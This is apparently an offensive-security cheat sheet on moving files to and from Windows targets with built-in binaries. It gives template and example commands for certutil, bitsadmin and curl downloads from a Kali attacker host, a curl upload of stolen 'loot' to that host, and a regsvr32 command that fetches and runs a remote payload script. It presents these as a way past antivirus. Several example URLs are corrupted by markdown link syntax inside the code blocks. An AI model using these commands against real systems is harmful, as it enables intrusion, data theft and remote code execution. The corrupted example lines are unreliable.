## Windows File Transfers (LOLBAS — Living Off The Land)

### Quick Placeholder Guide

* `<KALI_IP>`: IP address of your Kali attack machine (e.g., `10.10.17.197`).
* `<HTTP_PORT>`: Port where your Kali HTTP server is listening (e.g., `8000`).
* `<UPLOAD_PORT>`: Port where your Kali Nginx/upload server is listening (e.g., `9001`).
* `<REMOTE_FILE>`: Name of the file hosted on your Kali server (e.g., `good.txt`).
* `<DEST_PATH>`: Full destination path on the Windows target (e.g., `C:\Users\Public\good.txt`).
* `<LOCAL_FILE>`: Full path of the file on Windows you want to upload to Kali (e.g., `C:\Users\Public\loot.txt`).
* `<URL_PATH>`: Upload endpoint folder path on Kali (e.g., `/SecretUploadDirectory/`).
* `<DEST_FILENAME>`: Filename to save as on your Kali server (e.g., `loot.txt`).

---

### Theory: What is LOLBAS?

* **Core Concept:** **LOLBAS** stands for **Living Off The Land Binaries and Scripts** (`lolbas-project.github.io`). Instead of dropping external hacking tools onto a Windows target, we use native, built-in Windows executables to download or upload files.

* **Why Use Built-in Windows Binaries?**
  * **Trusted by the OS:** Microsoft digitally signs these executables, so basic antivirus controls usually allow them to run.
  * **No Installation Needed:** Available by default on Windows machines without needing admin privileges to install extra software.

---

### 1. Start HTTP Server on Kali (Host Files to Download)

**Template:**

```bash
python3 -m http.server <HTTP_PORT>
```

**Example:**

```bash
python3 -m http.server 8000
```

---

### 2. `certutil.exe` (Download Files on Windows)

`certutil.exe` is a native Windows certificate management utility commonly used to download files over HTTP/S.

**Template:**

```cmd
certutil.exe -urlcache -split -f "http://<KALI_IP>:<HTTP_PORT>/<REMOTE_FILE>" <DEST_PATH>
```

**Example:**

```cmd
certutil.exe -urlcache -split -f "[http://10.10.17.197:8000/good.txt](http://10.10.17.197:8000/good.txt)" C:\Users\Public\good.txt
```

---

### 3. `bitsadmin.exe` (Download Files on Windows)

`bitsadmin.exe` manages Background Intelligent Transfer Service (BITS) jobs and can download files in the background.

**Template:**

```cmd
bitsadmin /transfer myJob /download /priority normal "http://<KALI_IP>:<HTTP_PORT>/<REMOTE_FILE>" <DEST_PATH>
```

**Example:**

```cmd
bitsadmin /transfer myJob /download /priority normal "[http://10.10.17.197:8000/good.txt](http://10.10.17.197:8000/good.txt)" C:\Users\Public\good_bits.txt
```

---

### 4. Built-in `curl.exe` (Download & Upload on Windows 10/11+)

Modern Windows versions include `curl.exe` natively inside `System32`.

**Download Template:**

```cmd
curl.exe http://<KALI_IP>:<HTTP_PORT>/<REMOTE_FILE> -o <DEST_PATH>
```

**Download Example:**

```cmd
curl.exe [http://10.10.17.197:8000/good.txt](http://10.10.17.197:8000/good.txt) -o C:\Users\Public\good_curl.txt
```

**Upload Template (Requires Nginx PUT Server or Python `uploadserver` on Kali):**

```cmd
curl.exe -T <LOCAL_FILE> http://<KALI_IP>:<UPLOAD_PORT><URL_PATH><DEST_FILENAME>
```

**Upload Example:**

```cmd
curl.exe -T C:\Users\Public\loot.txt [http://10.10.17.197:9001/SecretUploadDirectory/loot.txt](http://10.10.17.197:9001/SecretUploadDirectory/loot.txt)
```

---

### 5. `regsvr32.exe` (Remote Script Execution)

Fetches and executes a remote `.sct` script directly over HTTP without saving it manually first.

**Template:**

```cmd
regsvr32.exe /s /n /u /i:http://<KALI_IP>:<HTTP_PORT>/<REMOTE_FILE> scrobj.dll
```

**Example:**

```cmd
regsvr32.exe /s /n /u /i:[http://10.10.17.197:8000/payload.sct](http://10.10.17.197:8000/payload.sct) scrobj.dll
```
